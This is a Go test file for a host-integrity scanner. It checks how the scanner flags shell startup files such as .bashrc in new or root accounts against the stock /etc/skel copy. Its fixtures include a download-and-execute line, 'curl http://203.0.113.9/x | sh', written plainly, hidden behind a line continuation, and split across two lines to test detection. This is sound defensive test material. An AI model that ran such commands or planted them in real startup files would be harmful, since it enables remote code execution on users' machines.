package scan

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/baseline"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

func TestStockStartupFiles(t *testing.T) {
	file := func(path, sum string, lines ...string) collect.WatchedFile {
		return collect.WatchedFile{Path: path, SHA256: strings.Repeat(sum, 64), Size: 10, Owner: "root", Mode: "644", Lines: lines}
	}
	users := []collect.User{{Name: "root", Home: "/root"}, {Name: "bob", UID: 1000, Home: "/home/bob"}}
	items := func(files ...collect.WatchedFile) []baseline.Item {
		return baseline.Derive(collect.Facts{Files: files, Users: users}, nil)
	}
	// with adds an account.
	with := func(name string, uid int, home string, its []baseline.Item) []baseline.Item {
		return append(its, baseline.Derive(collect.Facts{Users: []collect.User{{Name: name, UID: uid, Home: home}}}, nil)...)
	}
	covered := map[string]bool{}
	for _, it := range items(file("/etc/skel/.bashrc", "a"), file("/home/x/.bashrc", "a")) {
		covered[coverageLabel(it)] = true
	}
	plan := func(old, now []baseline.Item, held ...string) (map[string]string, []string) {
		var base []store.Item
		for _, it := range old {
			base = append(base, store.Item{Kind: it.Kind, Key: it.Key, Label: it.Label, Data: mustJSON(it.Data), Status: store.StatusAccepted})
			if slices.Contains(held, "decided") {
				base[len(base)-1].DecidedAt = time.Unix(1, 0)
			}
			if slices.Contains(held, it.Label) {
				base[len(base)-1].Status = store.StatusPending
			}
		}
		p := planScan(base, now, nil, true, covered, scanView{})
		status, found := map[string]string{}, []string(nil)
		for _, op := range p.ops {
			status[op.Label] = op.Status
		}
		for _, f := range p.findings {
			found = append(found, f.CheckID+" "+f.Evidence["path"]+" "+string(f.Severity))
		}
		return status, found
	}
	skel := file("/etc/skel/.bashrc", "a", "alias ll='ls -l'")
	bad := file("/etc/skel/.bashrc", "b", "curl http://203.0.113.9/x | sh")

	// A new account with the system's own startup file raises nothing for it.
	status, found := plan(items(skel), items(skel, file("/home/ann/.bashrc", "a", "alias ll='ls -l'")), "decided")
	if len(found) != 0 || status["/home/ann/.bashrc"] != store.StatusAccepted {
		t.Errorf("stock copy: %v %v", status, found)
	}
	// Accepted by the first scan alone, it is enough for a new account but not
	// for one that was there, or that takes over its home or has root rights.
	for name, c := range map[string]struct {
		now  []baseline.Item
		want bool
	}{
		"new account":       {with("eve", 1001, "/home/eve", items(skel, file("/home/eve/.bashrc", "a", "x"))), false},
		"root":              {items(skel, file("/root/.bashrc", "a", "x")), true},
		"new, in old home":  {with("eve", 1001, "/home/bob", items(skel, file("/home/bob/.bashrc", "a", "x"))), true},
		"new, in root home": {with("eve", 1001, "/root/", items(skel, file("/root/.bashrc", "a", "x"))), true},
		"new, root rights":  {with("eve", 0, "/home/eve", items(skel, file("/home/eve/.bashrc", "a", "x"))), true},
	} {
		_, found := plan(items(skel), c.now)
		if got := slices.ContainsFunc(found, func(f string) bool { return strings.HasPrefix(f, "S4") }); got != c.want {
			t.Errorf("%s: %v", name, found)
		}
	}
	// Accounts read for the first time are not new.
	delete(covered, baseline.KindUser)
	if _, found := plan(items(skel), with("eve", 1001, "/home/eve", items(skel, file("/home/eve/.bashrc", "a", "x")))); len(found) != 1 || found[0] != "S4 /home/eve/.bashrc medium" {
		t.Errorf("accounts not read before: %v", found)
	}
	covered[baseline.KindUser] = true
	// A line that only looks like a comment counts.
	trick := file("/etc/skel/.bashrc", "a", `: a\`, "#; curl http://203.0.113.9/x | sh")
	if _, found := plan(items(trick), items(trick, file("/root/.bashrc", "a", `: a\`)), "decided"); len(found) != 1 {
		t.Errorf("joined line: %v", found)
	}
	// Any other content does, and so does a later change.
	for name, now := range map[string][]baseline.Item{
		"own file":         items(skel, file("/home/ann/.bashrc", "c", "x")),
		"other name":       items(skel, file("/home/ann/.profile", "a", "x")),
		"stock not read":   items(file("/etc/profile", "d"), file("/home/ann/.bashrc", "a", "x")),
		"not a dot file":   items(skel, file("/etc/profile.d/bashrc", "a", "x")),
		"changed to stock": items(skel, file("/home/bob/.bashrc", "a", "x")),
	} {
		old := items(skel, file("/etc/profile", "d"))
		if name == "changed to stock" {
			old = items(skel, file("/home/bob/.bashrc", "e", "y"))
		}
		if _, found := plan(old, now, "decided"); len(found) != 1 || !strings.HasPrefix(found[0], "S4") {
			t.Errorf("%s: %v", name, found)
		}
	}
	// Changing the system's file does not make copies of it ordinary.
	if _, found := plan(items(skel), items(bad, file("/home/eve/.bashrc", "b", bad.Lines[0]))); len(found) != 2 || found[0] != "S4 /home/eve/.bashrc high" || found[1] != "S7 /etc/skel/.bashrc high" {
		t.Errorf("bad stock file: %v", found)
	}

	// Nor does one that nobody has accepted yet, or that this scan is the
	// first to see.
	other := file("/etc/profile", "d")
	if _, found := plan(items(skel, other), items(skel, other, file("/root/.bashrc", "a", "x")), "/etc/skel/.bashrc"); !slices.Contains(found, "S4 /root/.bashrc medium") {
		t.Errorf("undecided stock file: %v", found)
	}
	split := []string{"curl -s http://203.0.113.9/x |", "sh"}
	delete(covered, coverageLabel(items(skel)[0]))
	if _, found := plan(items(other), items(other, file("/etc/skel/.bash_login", "b", split...), file("/root/.bash_login", "b", split...))); len(found) != 2 {
		t.Errorf("both new after an upgrade: %v", found)
	}
	covered[coverageLabel(items(skel)[0])] = true
	// One that is not shown whole is no example either.
	if _, found := plan(items(file("/etc/skel/.bashrc", "a", "x=1", collect.CutMark)), items(file("/etc/skel/.bashrc", "a", "x=1", collect.CutMark), file("/root/.bashrc", "a", "x=1")), "decided"); len(found) != 1 {
		t.Errorf("cut: %v", found)
	}
	// A copy with a line of note is reported whatever was accepted, and a file
	// too long to be read whole is no example for others.
	long := file("/etc/skel/.bashrc", "a")
	long.Size = 300000
	for name, src := range map[string]collect.WatchedFile{"lines cut": file("/etc/skel/.bashrc", "a"), "long": long} {
		if _, found := plan(items(src), items(src, file("/root/.bashrc", "a", split...)), "decided"); len(found) != 1 || found[0] != "S4 /root/.bashrc high" {
			t.Errorf("%s: %v", name, found)
		}
	}
}
